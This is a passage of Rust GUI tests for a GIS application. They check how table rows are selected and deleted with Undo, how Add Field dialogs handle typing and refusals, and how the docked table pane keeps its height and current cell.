        let tb = app.session.project.table(id).unwrap();
        let mut st = TableState::default();
        let rows = |st: &TableState| table_rows(&st.table_selection, tb).to_vec();
        st.select_table_rows(tb, &[5, 1], "new");
        st.select_table_rows(tb, &[3, 5, 999], "add");
        assert_eq!(rows(&st), [1, 3, 5]);
        st.select_table_rows(tb, &[1, 7], "remove");
        assert_eq!(rows(&st), [3, 5]);
        let many: Vec<usize> = (0..150).rev().collect();
        st.select_table_rows(tb, &many, "add");
        assert_eq!(rows(&st), (0..150).collect::<Vec<_>>());
        st.select_table_rows(tb, &many[..100], "remove");
        assert_eq!(rows(&st), (0..50).collect::<Vec<_>>());
    }

    /// A standalone table's rows are selected as a layer's are (a click picks one, Ctrl-click adds
    /// or takes one away, Ctrl+A picks them all) and deleted by the toolbar, the row menu or the
    /// Delete key, each an Undo step. The selection is the table view's own: the map's selected
    /// feature is never deleted from there, and a change to the rows forgets it.
    #[test]
    fn a_standalone_tables_rows_are_selected_and_deleted() {
        use egui::Modifiers;
        use egui_kittest::kittest::NodeT;
        let (mut app, id) = places();
        app.run("select.rows", json!({"layer": id, "rows": [0]})).unwrap();
        let added = app.run("layer.addDataText", json!({"fileName": "sites.csv", "text": "Name\nEcho\nFoxtrot\nGolf\nHotel\n"})).unwrap();
        let table = added["id"].as_u64().and_then(|t| u32::try_from(t).ok()).unwrap();
        app.session.table_layer = None;
        app.session.table_standalone = Some(table);
        let mut h = window(app);
        let names = |h: &Window| -> Vec<String> {
            let t = &h.state().session.project.table(table).unwrap().dataset;
            (0..t.features.len()).map(|r| t.value(r, 0).to_string()).collect()
        };
        let selected = |h: &Window| crate::table::shown_table_selection(h.state()).map(|(_, rows)| rows.to_vec()).unwrap_or_default();
        let places = |h: &Window| h.state().session.map().layer(id).unwrap().dataset.features.len();
        let undo = |h: &mut Window| {
            h.state_mut().run("edit.undo", json!({})).unwrap();
            h.run_steps(2);
        };

        h.get_by_label("Foxtrot").click();
        h.run_steps(3);
        assert_eq!(selected(&h), [1]);
        h.get_by_label("Hotel").click_modifiers(Modifiers::COMMAND);
        h.run_steps(3);
        assert_eq!(selected(&h), [1, 3]);
        assert_eq!(h.state().session.map().layer(id).unwrap().selection, [0], "the map's selection is its own");
        let depth = h.state().session.undo_depth();
        h.get_by_label("Foxtrot").click_modifiers(Modifiers::COMMAND);
        h.run_steps(3);
        assert_eq!(selected(&h), [3]);
        assert_eq!(h.state().session.undo_depth(), depth, "selecting a table's rows is no Undo step");

        // A row deleted and another added elsewhere (a script, the command line) leave as many
        // rows as before, but row 3 now holds another record: the selection is forgotten.
        h.state_mut().run("edit.delete", json!({"table": table, "rows": [0]})).unwrap();
        h.state_mut().run("edit.addFeature", json!({"table": table, "attributes": {"Name": "India"}})).unwrap();
        h.run_steps(2);
        assert_eq!(names(&h), ["Foxtrot", "Golf", "Hotel", "India"]);
        assert!(selected(&h).is_empty(), "row 3 is India now, not the Hotel selected");
        undo(&mut h);
        undo(&mut h);
        assert_eq!(names(&h), ["Echo", "Foxtrot", "Golf", "Hotel"]);
        assert!(selected(&h).is_empty(), "nor after Undo");
        // (The table's last rows sit under the status bar and the notices in this window: the
        // clicks are on its first.)
        h.get_by_label("Foxtrot").click();
        h.run_steps(3);
        assert_eq!(selected(&h), [1]);

        // Selected only shows the selected rows.
        h.get_by_label("Selected only").click();
        h.run_steps(3);
        assert!(h.query_by_label("Echo").is_none() && h.query_by_label("Foxtrot").is_some());
        h.get_by_label("Selected only").click();
        h.run_steps(3);

        // The toolbar's Delete: one Undo step, and the selection is forgotten with the rows.
        h.get_by_label("Delete selected rows").click();
        h.run_steps(3);
        assert_eq!(names(&h), ["Echo", "Golf", "Hotel"]);
        assert!(selected(&h).is_empty());
        assert!(h.get_by_label("Delete selected rows").accesskit_node().is_disabled(), "nothing is selected");
        undo(&mut h);
        assert_eq!(names(&h), ["Echo", "Foxtrot", "Golf", "Hotel"]);

        // The Delete key deletes the table's selected rows, never the map's selected feature.
        h.get_by_label("Echo").click();
        h.run_steps(3);
        key(&mut h, egui::Key::Delete);
        assert_eq!(names(&h), ["Foxtrot", "Golf", "Hotel"]);
        assert_eq!(places(&h), 4, "the map's selected feature stays");
        undo(&mut h);
        // With nothing selected in the table, Delete still leaves the map's feature alone.
        key(&mut h, egui::Key::Delete);
        assert_eq!((names(&h).len(), places(&h)), (4, 4));
        assert!(h.state().session.notices.iter().any(|n| n.text == "Delete: nothing is selected"), "said why");

        // A key bound to delete given rows deletes those, not the rows selected in the view.
        let f9 = crate::keymap::Chord::parse("F9").unwrap();
        h.state_mut().ui.keymap.assign(f9, "edit.delete", json!({"table": table, "rows": [3]}));
        h.get_by_label("Echo").click();
        h.run_steps(3);
        assert_eq!(selected(&h), [0]);
        key(&mut h, egui::Key::F9);
        assert_eq!(names(&h), ["Echo", "Foxtrot", "Golf"], "row 3 went, not the selected Echo");
        assert_eq!(places(&h), 4);
        undo(&mut h);
        h.state_mut().ui.keymap.remove(f9);

        // Ctrl+A selects every row, and the row menu deletes them all. (The table's last rows sit
        // under the status bar in this window: the clicks are on its first.)
        h.get_by_label("Echo").click();
        h.run_steps(3);
        assert_eq!(selected(&h), [0]);
        h.key_press_modifiers(Modifiers::COMMAND, egui::Key::A);
        h.run_steps(2);
        assert_eq!(selected(&h), [0, 1, 2, 3]);
        h.get_by_label("Echo").click_secondary();
        h.run_steps(3);
        h.get_by_label("Delete 4 Rows Delete").click();
        h.run_steps(3);
        assert!(names(&h).is_empty());
        assert_eq!(places(&h), 4);
    }

    type Window = egui_kittest::Harness<'static, RustGisApp>;

    /// The whole window, as its frames run, so the keys are read where a frame reads them and the
    /// pane in use follows the pointer. No right pane: more room for the table and the map.
    fn window(mut app: RustGisApp) -> Window {
        app.ui.right_open.clear();
        app.ui.right = None;
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1200.0, 900.0)).with_max_steps(64).with_step_dt(0.25).build_ui_state(
            |ui, app: &mut RustGisApp| {
                let ctx = ui.ctx().clone();
                app.logic(&ctx);
                app.ui(ui);
            },
            app,
        );
        h.run_steps(6);
        h
    }

    /// In a layer's table, the toolbar's Delete and the Delete key take that table's selected rows
    /// and never the features selected in another layer (#5405): both are kept from running when
    /// only another layer has a selection. One Undo brings the rows back.
    #[test]
    fn a_layers_table_deletes_only_its_own_selected_rows() {
        use egui_kittest::kittest::NodeT;
        let (mut app, id) = places();
        let other = show_many(&mut app);
        app.session.table_layer = Some(id);
        app.run("select.rows", json!({"layer": other, "rows": [0]})).unwrap();
        let mut h = window(app);
        let left = |h: &Window| [id, other].map(|l| h.state().session.map().layer(l).unwrap().dataset.features.len());
        assert_eq!(left(&h), [4, 40]);

        assert!(h.get_by_label("Delete selected rows").accesskit_node().is_disabled(), "nothing is selected in this table");
        let row = h.get_by_label("Alpha").rect().center();
        wheel(&mut h, row, 1.0);
        key(&mut h, egui::Key::Delete);
        assert_eq!(left(&h), [4, 40], "nor does the key take the other layer's row");
        assert!(h.state().session.notices.iter().any(|n| n.text == "Delete: nothing is selected"), "said why");

        for by_key in [false, true] {
            h.state_mut().run("select.rows", json!({"layer": id, "rows": [0, 2], "mode": "new"})).unwrap();
            h.state_mut().run("select.rows", json!({"layer": other, "rows": [0], "mode": "add"})).unwrap();
            h.run_steps(2);
            if by_key {
                key(&mut h, egui::Key::Delete);
            } else {
                h.get_by_label("Delete selected rows").click();
                h.run_steps(3);
            }
            assert_eq!(left(&h), [2, 40], "by the key: {by_key}");
            h.state_mut().run("edit.undo", Value::Null).unwrap();
            h.run_steps(2);
            assert_eq!(left(&h), [4, 40], "one Undo brings them back");
        }

        h.state_mut().run("edit.enable", json!({"on": false})).unwrap();
        h.run_steps(2);
        assert!(h.get_by_label("Delete selected rows").accesskit_node().is_disabled(), "editing is off");
    }

    /// Add Field, Calculate Field and Select By Attributes, opened from the table's toolbar, open with
    /// the cursor in their text box, and a refused one gives it back: typing and Delete act on that
    /// box, and the row selected in the table behind stays (#5544, #5618).
    #[test]
    fn the_dialogs_of_the_toolbar_take_what_is_typed_and_delete_from_the_table() {
        // What is refused: an expression that doesn't read, and a field name already there.
        for (button, ok, refused) in
            [("Select By Attributes", "Apply", "nosuch"), ("Add field", "Add", "name"), ("Calculate field", "Calculate", "nosuch")]
        {
            let (mut app, id) = places();
            app.session.table_layer = Some(id);
            let mut h = window(app);
            let left = |h: &Window| h.state().session.map().layer(id).unwrap().dataset.features.len();
            let typed = |h: &Window| if ok == "Add" { h.state().dialogs.a.clone() } else { h.state().dialogs.text.clone() };
            h.get_by_label("Alpha").click();
            h.run_steps(3);
            // The ribbon, drawn before the table, has a Select By Attributes too.
            h.get_all_by_label(button).last().unwrap().click();
            h.run_steps(3);
            h.event(egui::Event::Text("area".into()));
            h.run_steps(2);
            assert_eq!(typed(&h), "area", "{button}: what is typed first");
            // Delete takes the letter after the cursor, not the row.
            key(&mut h, egui::Key::Home);
            key(&mut h, egui::Key::Delete);
            assert_eq!((typed(&h).as_str(), left(&h)), ("rea", 4), "{button}: Delete");

            h.key_press_modifiers(egui::Modifiers::COMMAND, egui::Key::A);
            h.run_steps(2);
            h.event(egui::Event::Text(refused.into()));
            h.run_steps(2);
            // Select By Attributes' Selection Type, picked meanwhile.
            h.state_mut().dialogs.mode = "add";
            h.get_by_role_and_label(egui::accesskit::Role::Button, ok).click();
            h.run_steps(3);
            assert!(h.state().dialogs.error.is_some(), "{button}: refused");
            key(&mut h, egui::Key::Home);
            key(&mut h, egui::Key::Delete);
            assert_eq!((typed(&h).as_str(), left(&h)), (&refused[1..], 4), "{button}: Delete once refused");
            assert_eq!(h.state().dialogs.mode, "add", "{button}: the Selection Type stays");
        }

        // Add Field and Calculate Field from a standalone table's toolbar go through `open_on_table`.
        for (button, ok, refused) in [("Add field", "Add", "name"), ("Calculate field", "Calculate", "nosuch")] {
            let (mut app, _) = places();
            let added =
                app.run("layer.addDataText", json!({"fileName": "sites.csv", "text": "Name\nEcho\nFoxtrot\nGolf\nHotel\n"})).unwrap();
            let table = added["id"].as_u64().and_then(|t| u32::try_from(t).ok()).unwrap();
            app.session.table_layer = None;
            app.session.table_standalone = Some(table);
            let mut h = window(app);
            let left = |h: &Window| h.state().session.project.table(table).unwrap().dataset.features.len();
            let typed = |h: &Window| if ok == "Add" { h.state().dialogs.a.clone() } else { h.state().dialogs.text.clone() };
            h.get_by_label("Echo").click();
            h.run_steps(3);
            h.get_all_by_label(button).last().unwrap().click();
            h.run_steps(3);
            h.event(egui::Event::Text("area".into()));
            h.run_steps(2);
            assert_eq!(typed(&h), "area", "standalone {button}: what is typed first");
            key(&mut h, egui::Key::Home);
            key(&mut h, egui::Key::Delete);
            assert_eq!((typed(&h).as_str(), left(&h)), ("rea", 4), "standalone {button}: Delete");

            h.key_press_modifiers(egui::Modifiers::COMMAND, egui::Key::A);
            h.run_steps(2);
            h.event(egui::Event::Text(refused.into()));
            h.run_steps(2);
            h.get_by_role_and_label(egui::accesskit::Role::Button, ok).click();
            h.run_steps(3);
            assert!(h.state().dialogs.error.is_some(), "standalone {button}: refused");
            key(&mut h, egui::Key::Home);
            key(&mut h, egui::Key::Delete);
            assert_eq!((typed(&h).as_str(), left(&h)), (&refused[1..], 4), "standalone {button}: Delete once refused");
        }
    }

    /// Add Field scrolls the table sideways to the new column, a layer's or a standalone table's
    /// (#5556).
    #[test]
    fn add_field_scrolls_to_the_new_column() {
        let names: Vec<String> = (0..14).map(|c| format!("field{c}")).collect();
        for standalone in [false, true] {
            let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
            if standalone {
                let text = format!("{}\n{}\n", names.join(","), vec!["1"; names.len()].join(","));
                let added = app.run("layer.addDataText", json!({"fileName": "wide.csv", "text": text})).unwrap();
                app.session.table_standalone = added["id"].as_u64().and_then(|t| u32::try_from(t).ok());
            } else {
                let columns = fields(&names.iter().map(String::as_str).collect::<Vec<_>>());
                let mut ds = Dataset::new("Wide", rustgis_engine::data::GeometryType::Point, columns);
                ds.push(None, (0..14).map(V::Int).collect());
                let id = app.session.map_mut().add_dataset(ds);
                app.session.table_layer = Some(id);
                app.run("edit.enable", json!({"on": true})).unwrap();
            }
            let mut h = window(app);
            assert!(h.get_by_label("field13").rect().left() > 1200.0, "wider than the window");
            h.get_by_label("Add field").click();
            h.run_steps(3);
            h.event(egui::Event::Text("visited".into()));
            h.run_steps(2);
            h.get_by_role_and_label(egui::accesskit::Role::Button, "Add").click();
            h.run_steps(4);
            let column = h.get_by_label("visited").rect();
            assert!(column.left() > 0.0 && column.right() <= 1200.0, "standalone {standalone}: {column:?}");
        }
    }

    /// A field that is refused, or is added to a layer or table whose view isn't shown, scrolls
    /// nothing; targets given by name resolve the same way as the engine, and a project change
    /// clears any pending reveal.
    #[test]
    fn add_field_scrolls_only_to_a_field_added_to_the_table_shown() {
        let (mut app, id) = places();
        app.session.table_layer = Some(id);
        app.run("edit.enable", json!({"on": true})).unwrap();
        let other = app.session.map_mut().add_dataset(Dataset::new("Other", rustgis_engine::data::GeometryType::Point, fields(&["a"])));
        app.session.active_layer = Some(other);
        add_field(&mut app, json!({"name": "added", "type": "text"})).unwrap();
        assert!(app.table.reveal_field.is_none(), "another layer's");
        assert!(add_field(&mut app, json!({"layer": other, "name": "added", "type": "text"})).is_err());
        let taken = app.session.map().layer(id).unwrap().dataset.fields[0].name.clone();
        assert!(add_field(&mut app, json!({"layer": id, "name": taken, "type": "text"})).is_err());
        assert!(app.table.reveal_field.is_none(), "refused");
        let layer_name = app.session.map().layer(id).unwrap().name.clone();
        add_field(&mut app, json!({"layer": layer_name, "name": "by_name", "type": "text"})).unwrap();
        assert_eq!(app.table.reveal_field.as_ref().map(|(_, n)| n.as_str()), Some("by_name"));
        // Adding to a standalone table named as text while a layer table is shown does not
        // fall back to the active layer or overwrite the displayed table's pending reveal.
        let added_table = app.run("layer.addDataText", json!({"fileName": "sites.csv", "text": "a\n1\n"})).unwrap();
        let table_id = added_table["id"].as_u64().and_then(|t| u32::try_from(t).ok()).unwrap();
        add_field(&mut app, json!({"table": "sites", "name": "notes", "type": "text"})).unwrap();
        assert_eq!(app.table.reveal_field.as_ref().map(|(_, n)| n.as_str()), Some("by_name"));
        // Switching to the standalone table and adding by name targets that table.
        app.session.table_layer = None;
        app.session.table_standalone = Some(table_id);
        add_field(&mut app, json!({"table": "sites", "name": "extra", "type": "text"})).unwrap();
        assert_eq!(app.table.reveal_field, Some((ViewKey::Table(table_id), "extra".into())));
        // A new project clears any pending reveal.
        app.run("project.new", json!({})).unwrap();
        prune_views(&mut app);
        assert!(app.table.reveal_field.is_none());
    }

    /// On the desktop read queue, queued Add Field calls carry their own reveal instead of sharing
    /// one slot, a queued duplicate fails with a notice and does not scroll, and an add that lands
    /// after the table closes is ignored.
    #[cfg(not(target_arch = "wasm32"))]
    #[test]
    fn add_field_queued_on_desktop_reveals_each_landed_field_and_skips_failures() {
        let (mut app, id) = places();
        app.reads_off_frame = true;
        app.session.table_layer = Some(id);
        let other = app.session.map_mut().add_dataset(Dataset::new("Other", rustgis_engine::data::GeometryType::Point, fields(&["a"])));
        app.run("edit.enable", json!({"on": true})).unwrap();
        let view = ViewKey::Layer(app.session.map().layer(id).unwrap().instance_id());

        // Queue an add for another layer first, then an add for the shown layer behind it: the
        // first completion must not consume or clear the second command's reveal.
        add_field(&mut app, json!({"layer": other, "name": "other_col", "type": "text"})).unwrap();
        add_field(&mut app, json!({"layer": id, "name": "shown_col", "type": "text"})).unwrap();
        assert!(app.table.reveal_field.is_none(), "not revealed before landing");
        while crate::readjob::land(&mut app) {
            std::thread::yield_now();
        }
        assert_eq!(app.table.reveal_field.take(), Some((view, "shown_col".into())));

        // Queue two adds on the same layer: the second is refused at landing because the first
        // changed the schema, so the first's reveal is kept and the refusal reports a notice.
        let before_schema_notices = app.session.notices.len();
        add_field(&mut app, json!({"layer": id, "name": "first_col", "type": "text"})).unwrap();
        add_field(&mut app, json!({"layer": id, "name": "second_col", "type": "text"})).unwrap();
        while crate::readjob::land(&mut app) {
            std::thread::yield_now();
        }
        assert_eq!(app.table.reveal_field.take(), Some((view, "first_col".into())));
        assert!(
            app.session.notices[before_schema_notices..].iter().any(|n| n.error && n.text.contains("the layer changed")),
            "refused second queued add must report a notice: {:?}",
            &app.session.notices[before_schema_notices..]
        );

        // A queued duplicate fails asynchronously: surfaces a notice and does not scroll.
        let before_notices = app.session.notices.len();
        add_field(&mut app, json!({"layer": id, "name": "first_col", "type": "text"})).unwrap();
        assert!(app.table.reveal_field.is_none(), "duplicate not revealed before landing");
        while crate::readjob::land(&mut app) {
            std::thread::yield_now();
        }
        assert!(app.table.reveal_field.is_none(), "failed add must not reveal");
        assert!(
            app.session.notices[before_notices..].iter().any(|n| n.text.contains("already exists")),
            "failed queued add must report a notice: {:?}",
            &app.session.notices[before_notices..]
        );

        // An add that lands after the table closes must not leave a stale reveal.
        add_field(&mut app, json!({"layer": id, "name": "after_close", "type": "text"})).unwrap();
        app.session.table_layer = None;
        while crate::readjob::land(&mut app) {
            std::thread::yield_now();
        }
        assert!(app.table.reveal_field.is_none(), "closed table must not store reveal");
    }

    /// The table's Delete goes by its layer, whichever is picked in Layers (#5405): a layer read in
    /// place from its file, picked there, doesn't stop it; that layer's own rows are refused, for
    /// that reason, with another picked.
    #[cfg(not(target_arch = "wasm32"))]
    #[test]
    fn a_layers_table_deletes_whichever_layer_is_picked_in_layers() {
        use rustgis_engine::data::{Geometry, GeometryType, raster::Crs, source::gpkg};
        use rustgis_engine::geom::{Coord, Extent};
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("wells.gpkg");
        let mut wells = Dataset::new("wells", GeometryType::Point, fields(&["kind"]));
        wells.push(Some(Geometry::Point(Coord::new(1.0, 2.0))), vec![V::Text("a".into())]);
        gpkg::write_in(&wells, &path, Crs::LonLat).unwrap();
        let (mut app, id) = places();
        let added = app.run("layer.addData", json!({"path": path, "stream": true})).unwrap();
        let streamed = added["layer"].as_u64().unwrap() as u32;
        let layer = app.session.map_mut().layer_mut(streamed).unwrap();
        layer.sync_source(&Extent::new(-10.0, -10.0, 10.0, 10.0), true);
        assert!(layer.is_streamed() && layer.dataset.features.len() == 1);
        app.run("select.rows", json!({"layer": streamed, "rows": [0]})).unwrap();
        app.session.active_layer = Some(id);
        assert!(layer_delete_refusal(&app, streamed).is_some_and(|why| why.contains("read in place")));

        app.run("select.rows", json!({"layer": id, "rows": [0], "mode": "new"})).unwrap();
        app.session.active_layer = Some(streamed);
        app.session.table_layer = Some(id);
        let mut h = window(app);
        let left = |h: &Window| h.state().session.map().layer(id).unwrap().dataset.features.len();
        assert_eq!(h.state().session.active_layer, Some(streamed));
        h.get_by_label("Delete selected rows").click();
        h.run_steps(3);
        assert_eq!(left(&h), 3, "the toolbar's");
        h.state_mut().run("select.rows", json!({"layer": id, "rows": [0], "mode": "new"})).unwrap();
        let row = h.get_by_label("Bravo").rect().center();
        wheel(&mut h, row, 1.0);
        key(&mut h, egui::Key::Delete);
        assert_eq!(left(&h), 2, "the key's");
    }

    /// Graphics are deleted with editing off, from their table too while a feature is selected in
    /// another layer, which stays (#5405).
    #[test]
    fn a_graphics_table_deletes_with_editing_off_whatever_else_is_selected() {
        use egui_kittest::kittest::NodeT;
        let (mut app, id) = places();
        let text = json!({"shape": "text", "points": [[5.0, 5.0]], "text": "Here"});
        let graphics = app.run("graphics.add", text).unwrap()["layer"].as_u64().unwrap() as u32;
        app.run("edit.enable", json!({"on": false})).unwrap();
        app.run("select.rows", json!({"layer": graphics, "rows": [0], "mode": "new"})).unwrap();
        app.run("select.rows", json!({"layer": id, "rows": [0], "mode": "add"})).unwrap();
        app.session.table_layer = Some(graphics);
        let mut h = window(app);
        let left = |h: &Window| [graphics, id].map(|l| h.state().session.map().layer(l).unwrap().dataset.features.len());
        assert_eq!(left(&h), [1, 4]);

        h.get_by_label("Here").click_secondary();
        h.run_steps(3);
        assert!(!h.get_by_label("Delete Delete").accesskit_node().is_disabled(), "in the row's menu");
        h.key_press(egui::Key::Escape);
        h.run_steps(3);
        h.get_by_label("Delete selected rows").click();
        h.run_steps(3);
        assert_eq!(left(&h), [0, 4]);
    }

    /// With editing off and only a graphics layer selected, a regular layer's table still refuses
    /// Delete rather than inheriting the graphics layer's edit-off allowance.
    #[test]
    fn regular_table_refuses_delete_when_editing_off_even_if_graphics_selected() {
        let (mut app, id) = places();
        let text = json!({"shape": "text", "points": [[5.0, 5.0]], "text": "Here"});
        let graphics = app.run("graphics.add", text).unwrap()["layer"].as_u64().unwrap() as u32;
        app.run("edit.enable", json!({"on": false})).unwrap();
        app.run("select.rows", json!({"layer": graphics, "rows": [0], "mode": "new"})).unwrap();
        let layer = app.session.map().layer(id).unwrap();
        assert!(row_delete_refusal(&app, layer).is_some(), "regular layer still needs editing");
    }

    /// If table Delete is refused before deleting, other layers' selections, Undo/Redo history,
    /// and the session state (journal chain) stay untouched.
    #[test]
    fn failed_table_delete_restores_other_layers_selection() {
        let (mut app, id) = places();
        let other = show_many(&mut app);
        // Turn editing off first, then build selections plus a real Redo step before calling Delete.
        app.run("edit.enable", json!({"on": false})).unwrap();
        app.run("select.rows", json!({"layer": id, "rows": [0], "mode": "new"})).unwrap();
        app.run("select.rows", json!({"layer": other, "rows": [0, 1], "mode": "add"})).unwrap();
        app.run("select.rows", json!({"layer": id, "rows": [1], "mode": "add"})).unwrap();
        app.run("edit.undo", Value::Null).unwrap();
        assert!(app.session.can_redo(), "precondition: Redo has a step");
        let state_before = app.session.state();
        let depth_before = app.session.undo_depth();
        let mark = app.session.notice_mark();
        delete_layer_rows(&mut app, id);
        assert_eq!(app.session.map().layer(id).unwrap().dataset.features.len(), 4, "no row deleted");
        assert_eq!(app.session.map().layer(id).unwrap().selection, [0], "table layer selection preserved");
        assert_eq!(app.session.map().layer(other).unwrap().selection, [0, 1], "other layer selection preserved");
        assert_eq!(app.session.state(), state_before, "session state unchanged for the journal");
        assert_eq!(app.session.undo_depth(), depth_before, "no stray Select Rows undo step");
        assert!(app.session.can_redo(), "existing Redo step preserved");
        assert!(app.session.notices_since(mark).iter().any(|n| n.error), "refusal notice shown");
    }

    /// An app whose table shows "Places", with fields Name, Note and Rank and editing on: four
    /// points whose names and ranks sort them differently.
    fn places() -> (RustGisApp, u32) {
        use rustgis_engine::data::{FieldType, Geometry, GeometryType};
        use rustgis_engine::geom::Coord;
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let schema = vec![Field::new("Name", FieldType::Text), Field::new("Note", FieldType::Text), Field::new("Rank", FieldType::Integer)];
        let mut ds = Dataset::new("Places", GeometryType::Point, schema);
        for (i, (name, rank)) in [("Alpha", 3), ("Bravo", 1), ("Charlie", 4), ("Delta", 2)].into_iter().enumerate() {
            let at = Geometry::Point(Coord::new(10.0 * i as f64, 0.0));
            ds.push(Some(at), vec![V::Text(name.into()), V::Text(format!("note {name}")), V::Int(rank)]);
        }
        let id = app.session.map_mut().add_dataset(ds);
        app.session.table_layer = Some(id);
        app.run("edit.enable", json!({"on": true})).unwrap();
        (app, id)
    }

    /// The docked table's top edge: where the view above it ends.
    fn table_top(h: &Window) -> f32 {
        h.state().ui.in_use.view().expect("the view was drawn").bottom()
    }

    /// Adds a layer of 40 rows, more than the docked table has room for, and shows its table.
    fn show_many(app: &mut RustGisApp) -> u32 {
        let mut ds = Dataset::new("Many", rustgis_engine::data::GeometryType::Point, fields(&["Name"]));
        for i in 0..40 {
            ds.push(None, vec![V::Text(format!("row {i}"))]);
        }
        let id = app.session.map_mut().add_dataset(ds);
        app.session.table_layer = Some(id);
        id
    }

    /// Drags the docked table's top edge to `to`, grabbed just inside the pane, as the map's own
    /// drag sense is on top at the boundary.
    fn drag_table_edge(h: &mut Window, to: f32) {
        let view = h.state().ui.in_use.view().expect("the view was drawn");
        let from = egui::pos2(view.center().x, view.bottom() + 2.0);
        h.hover_at(from);
        h.step();
        h.drag_at(from);
        h.step();
        for part in [0.3, 0.6, 1.0] {
            h.hover_at(egui::pos2(from.x, from.y + (to - from.y) * part));
            h.step();
        }
        h.event(egui::Event::PointerButton {
            pos: egui::pos2(from.x, to),
            button: egui::PointerButton::Primary,
            pressed: false,
            modifiers: egui::Modifiers::NONE,
        });
        h.run_steps(4);
    }

    /// #5408: egui keeps a panel's edge where its content ends, so a table of few rows shrank its
    /// pane, and it stayed small once the rows were back.
    #[test]
    fn the_docked_table_keeps_its_height_however_few_rows_it_shows() {
        let (mut app, few) = places();
        let many = show_many(&mut app);
        let mut h = window(app);
        let top = table_top(&h);
        let same = |h: &Window, when: &str| {
            let now = table_top(h);
            assert!((now - top).abs() <= 1.0, "{when}: the table's top edge went from {top} to {now}");
        };

        h.state_mut().table.seed_filter_for_tests("zzz");
        h.run_steps(4);
        same(&h, "no rows");
        h.state_mut().table.seed_filter_for_tests("");
        h.run_steps(4);
        same(&h, "the filter cleared");

        h.state_mut().session.run("select.rows", &json!({"layer": many, "rows": [0], "mode": "new"})).unwrap();
        h.state_mut().table.seed_selected_only_for_tests(true);
        h.run_steps(4);
        same(&h, "one selected row");
        h.state_mut().table.seed_selected_only_for_tests(false);
        h.run_steps(4);
        same(&h, "every row again");

        h.state_mut().session.table_layer = Some(few);
        h.run_steps(4);
        same(&h, "a layer of four rows");
    }

    /// #5408: a layer of few rows opens at the pane's default height, not at its rows'.
    #[test]
    fn a_table_of_few_rows_opens_as_tall_as_one_of_many() {
        let (app, _) = places();
        let few = table_top(&window(app));
        let (mut app, _) = places();
        show_many(&mut app);
        let many = table_top(&window(app));
        assert!((few - many).abs() <= 1.0, "the table's top edge is at {few} with four rows, {many} with 40");
    }

    /// #5408: with no rows, the pane sprang back when its edge was let go.
    #[test]
    fn a_table_with_no_rows_keeps_the_height_it_is_dragged_to() {
        let (app, _) = places();
        let mut h = window(app);
        h.state_mut().table.seed_filter_for_tests("zzz");
        h.run_steps(4);
        let to = table_top(&h) + 2.0 - 150.0;
        drag_table_edge(&mut h, to);
        let top = table_top(&h);
        assert!((top - to).abs() < 3.0, "let go at {to}, the table's top edge is at {top}");
    }

    /// An arrow held in a table that closes acts no more, in it or in the next table shown, until
    /// it is let go.
    #[test]
    fn an_arrow_held_in_a_table_that_closed_moves_no_cell() {
        let (app, id) = places();
        let mut h = window(app);
        h.get_by_label("Bravo").click();
        h.run_steps(3);
        h.key_down(egui::Key::ArrowDown);
        h.run_steps(2);
        assert_eq!(current(&h), at("Charlie", "Name"));
        h.state_mut().session.table_layer = None;
        h.run_steps(2);
        h.state_mut().session.table_layer = Some(id);
        h.run_steps(2);
        h.get_by_label("Bravo").click();
        h.run_steps(3);
        assert_eq!(current(&h), at("Bravo", "Name"));
        // Still held: a repeat.
        h.key_down(egui::Key::ArrowDown);
        h.run_steps(2);
        assert_eq!(current(&h), at("Bravo", "Name"), "the repeat of a key held in the closed table");
        h.key_up(egui::Key::ArrowDown);
        h.run_steps(2);
        h.key_press(egui::Key::ArrowDown);
        h.run_steps(2);
        assert_eq!(current(&h), at("Charlie", "Name"), "pressed again, it moves");
    }

    /// Of two fields of one name, one is deleted: which of them the current cell was in can't be
    /// told any more, so there is none, rather than one in the field that is left.
    #[test]
    fn the_current_cell_goes_when_a_field_of_its_name_does() {
        use rustgis_engine::data::{FieldType, Geometry, GeometryType};
        use rustgis_engine::geom::Coord;
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let schema = vec![Field::new("Name", FieldType::Text), Field::new("v", FieldType::Text), Field::new("v", FieldType::Text)];
        let mut ds = Dataset::new("Twins", GeometryType::Point, schema);
        ds.push(
            Some(Geometry::Point(Coord::new(0.0, 0.0))),
            vec![V::Text("Alpha".into()), V::Text("first".into()), V::Text("second".into())],
        );
        let id = app.session.map_mut().add_dataset(ds);
        app.session.table_layer = Some(id);
        let mut h = window(app);
        h.get_by_label("first").click();
        h.run_steps(3);
        assert!(h.state().table.current.is_some(), "the click made the cell current");
        // An unrelated field added leaves it.
        h.state_mut().run("edit.addField", json!({"layer": id, "name": "Rank", "type": "long"})).unwrap();
        h.run_steps(3);
        assert!(h.state().table.current.is_some(), "another field added leaves the current cell");
        h.state_mut().run("edit.deleteField", json!({"layer": id, "field": "v"})).unwrap();
        h.run_steps(3);
        assert!(h.state().table.current.is_none(), "one of the two fields named v has gone");
    }

    /// The current cell as its row's Name and its field's name, "Feature ID" for that column.
    fn current(h: &Window) -> Option<(String, String)> {
        let app = h.state();
        let ds = match app.session.table_layer {
            Some(id) => &app.session.map().layer(id)?.dataset,
            None => &app.session.project.table(app.session.table_standalone?)?.dataset,
        };
        let (row, field) = app.table.current.as_ref()?.mark(ds)?;
        let field = field.map_or_else(|| "Feature ID".to_string(), |i| ds.fields[i].name.clone());
        Some((ds.value(row, ds.field_index("Name")?).to_string(), field))
    }

    /// What [`current`] answers for the cell of the row named `name`, in `field`.
    fn at(name: &str, field: &str) -> Option<(String, String)> {
        Some((name.to_string(), field.to_string()))
    }

    /// A key pressed and let go.
    fn key(h: &mut Window, key: egui::Key) {
        h.key_press(key);
        h.run_steps(2);
    }

    /// A turn of the mouse wheel at `pos`, which makes the pane there the one in use.
    fn wheel(h: &mut Window, pos: egui::Pos2, lines: f32) {
        h.event(egui::Event::PointerMoved(pos));
        h.step();
        h.event(egui::Event::MouseWheel {
            unit: egui::MouseWheelUnit::Line,
            delta: vec2(0.0, lines),
            modifiers: egui::Modifiers::NONE,
            phase: egui::TouchPhase::Move,
            source: egui::MouseWheelSource::Wheel,
        });
        h.run_steps(8);
    }

    /// Where the map or the layout is, above the table.
    const ON_THE_VIEW: egui::Pos2 = egui::pos2(700.0, 350.0);

